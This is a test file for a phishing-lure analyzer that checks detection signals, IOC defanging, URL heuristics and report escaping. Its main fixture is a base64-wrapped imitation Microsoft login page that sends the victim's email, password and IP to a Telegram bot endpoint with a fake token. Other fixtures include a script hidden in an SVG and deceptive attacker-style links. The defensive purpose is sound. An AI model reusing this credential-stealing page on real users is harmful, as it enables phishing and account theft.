"""Tests use small, inert look-alikes of real phishing kits.

All endpoints point at reserved or fake values (example domains, fake bot
tokens), so none of these fixtures can send data anywhere.
"""

import base64
import json
from email.message import EmailMessage

import pytest

from lure_inspector import ioc
from lure_inspector.analyzer import analyze_file, analyze_text, analyze_url
from lure_inspector.cli import main
from lure_inspector.decode import decode_layers
from lure_inspector.report import render_html

INNER_KIT = """
<html><head><title>Sign in to your Microsoft account</title></head><body>
<form id="f"><input type="email" name="login" id="email"><input type="password" name="passwd">
<button>Sign in</button></form>
<script>
document.addEventListener('contextmenu', function(e){ e.preventDefault(); });
var em = window.location.hash.substr(1); if (em.indexOf('@') > 0) { document.getElementById('email').value = em; }
fetch('https://ipapi.co/json/').then(r => r.json()).then(geo => {
  document.getElementById('f').onsubmit = function(){
    var p = document.querySelector('[name=passwd]').value;
    fetch('https://api.telegram.org/bot1234567890:TESTTOKEN_not_real/sendMessage', {method:'POST', body: em + p + geo.ip});
    return false; };
});
</script></body></html>
"""
KIT = (
    "<html><body><script>document.write(atob('"
    + base64.b64encode(INNER_KIT.encode()).decode()
    + "'));</script></body></html>"
)
BENIGN = """
<html><head><title>Notes on gardening</title></head><body>
<h1>Tomatoes in December</h1><p>Read more on <a href="https://en.wikipedia.org/wiki/Tomato">Wikipedia</a>.</p>
<form action="/subscribe"><input type="email" name="email"><button>Subscribe</button></form>
<script>document.querySelector('h1').classList.add('ready');</script></body></html>
"""


def signal_ids(result):
    return {s.id for s in result.signals}


def test_layered_kit_is_dangerous():
    r = analyze_text(KIT, "invoice.html")
    found = signal_ids(r)
    assert r.verdict == "DANGEROUS"
    for expected in ("hidden-html", "password-field", "brand-login", "telegram-exfil",
                     "geo-lookup", "victim-prefill", "anti-analysis", "js-send-password"):
        assert expected in found, expected
    telegram = next(s for s in r.signals if s.id == "telegram-exfil")
    assert "TESTTOKEN" not in telegram.evidence and "→ atob()" in telegram.source


def test_benign_page_has_no_strong_signs():
    r = analyze_text(BENIGN, "blog.html")
    assert r.verdict == "NO STRONG SIGNS", r.to_dict()


def test_iocs_are_defanged():
    r = analyze_text(KIT, "kit.html")
    assert all("://" not in d for d in r.iocs["domains"])
    assert "api[.]telegram[.]org" in r.iocs["domains"]
    assert all(u.startswith("hxxp") for u in r.iocs["urls"])


def test_form_to_external_service_and_deceptive_link():
    page = """<form action="https://formspree.io/f/abc"><input type="password" name="pw"></form>
    <a href="http://login.evil.example/p">www.paypal.com</a>"""
    found = signal_ids(analyze_text(page))
    assert {"form-exfil", "password-field", "deceptive-link"} <= found


def test_svg_with_script(tmp_path):
    svg = tmp_path / "scan.svg"
    svg.write_text('<svg xmlns="http://www.w3.org/2000/svg"><script>eval(atob("YWxlcnQoMSk="))</script></svg>')
    r = analyze_file(svg)
    assert r.kind == "svg" and "svg-script" in signal_ids(r)


def make_eml(tmp_path, attachment_name, attachment_body, ctype=("text", "html")):
    msg = EmailMessage()
    msg["From"] = "Microsoft Account Team <no-reply@secure-docs.example>"
    msg["Reply-To"] = "billing@other-company.example"
    msg["To"] = "you@example.com"
    msg["Subject"] = "Action required: verify your password"
    msg["Authentication-Results"] = "mx.example.com; spf=fail smtp.mailfrom=secure-docs.example; dkim=none"
    msg.set_content("Please open the attached document.")
    msg.add_attachment(attachment_body, maintype=ctype[0], subtype=ctype[1], filename=attachment_name)
    path = tmp_path / "message.eml"
    path.write_bytes(bytes(msg))
    return path


def test_email_with_html_attachment(tmp_path):
    r = analyze_file(make_eml(tmp_path, "Invoice_8812.html", INNER_KIT.encode()))
    found = signal_ids(r)
    assert r.kind == "email" and r.verdict == "DANGEROUS"
    assert {"sender-spoof", "reply-to-mismatch", "auth-fail", "html-attachment", "telegram-exfil"} <= found
    assert r.meta["attachments"] == ["Invoice_8812.html"]


def test_email_with_disk_image_attachment(tmp_path):
    r = analyze_file(make_eml(tmp_path, "scan.iso", b"\x00" * 64, ("application", "octet-stream")))
    assert "risky-attachment" in signal_ids(r)


@pytest.mark.parametrize("url,expected", [
    ("http://microsoft365-login.verify-account.top/x", {"url-brand-lookalike", "url-risky-tld"}),
    ("http://192.168.1.10/login", {"url-ip-host"}),
    ("https://xn--pypal-4ve.com/", {"url-punycode"}),
    ("https://www.paypal.com@evil.example/", {"url-at-sign"}),
    ("https://docs-share-0042.netlify.app/", {"free-hosting"}),
    ("https://login.microsoftonline.com/common", set()),
    ("https://www.pineapple.com/", set()),
])
def test_url_heuristics(url, expected):
    assert signal_ids(analyze_url(url)) == expected


def test_decoders():
    layers = dict(decode_layers(
        "String.fromCharCode(60,102,111,114,109,32,97,99,116,105,111,110,62) "
        "unescape('%3C%69%6E%70%75%74%20%74%79%70%65%3D%70%61%73%73%3E') "
        r"'\x3c\x73\x63\x72\x69\x70\x74\x3e\x61\x6c\x65\x72\x74'"
    ))
    assert layers["fromCharCode"] == "<form action>"
    assert layers["percent-encoding"] == "<input type=pass>"
    assert layers["hex escapes"].startswith("<script>")


def test_defang():
    assert ioc.defang("https://evil.example/a.b") == "hxxps://evil[.]example/a.b"
    assert ioc.defang("x@evil.example") == "x@evil[.]example"
    assert ioc.defang("evil.example") == "evil[.]example"


def test_html_report_escapes(tmp_path):
    r = analyze_text('<title><script>alert(1)</script> Microsoft sign in</title><input type="password">')
    page = render_html([r])
    assert "<script>alert(1)</script>" not in page


def test_cli_exit_codes_and_json(tmp_path, capsys):
    bad, good = tmp_path / "kit.html", tmp_path / "ok.html"
    bad.write_text(KIT)
    good.write_text(BENIGN)
    assert main([str(good), "-q"]) == 0
    assert main([str(bad), "-q"]) == 2
    assert main([str(tmp_path), "--json", "-"]) == 2
    data = json.loads(capsys.readouterr().out)
    assert {d["verdict"] for d in data} == {"DANGEROUS", "NO STRONG SIGNS"}
    assert main([str(tmp_path / "missing.html"), "-q"]) == 3


def test_cli_url_and_html_report(tmp_path):
    out = tmp_path / "r.html"
    assert main(["http://paypal-secure.verify-login.top/a", "-q", "--html", str(out)]) == 1
    assert "hxxp://paypal-secure[.]verify-login[.]top" in out.read_text()


def test_common_benign_patterns_are_not_flagged():
    page = """<html><head><title>Docs</title></head><body>
    <a href="https://cdn.example.org/files/report.pdf">report.pdf</a>
    <a href="https://www.example.org/about">example.org</a>
    <script>
      const params = new URLSearchParams(location.search); const tab = params.get('tab');
      document.getElementById('mailchimp-signup').hidden = !tab;
    </script></body></html>"""
    found = signal_ids(analyze_text(page))
    assert not ({"deceptive-link", "victim-prefill"} & found), found
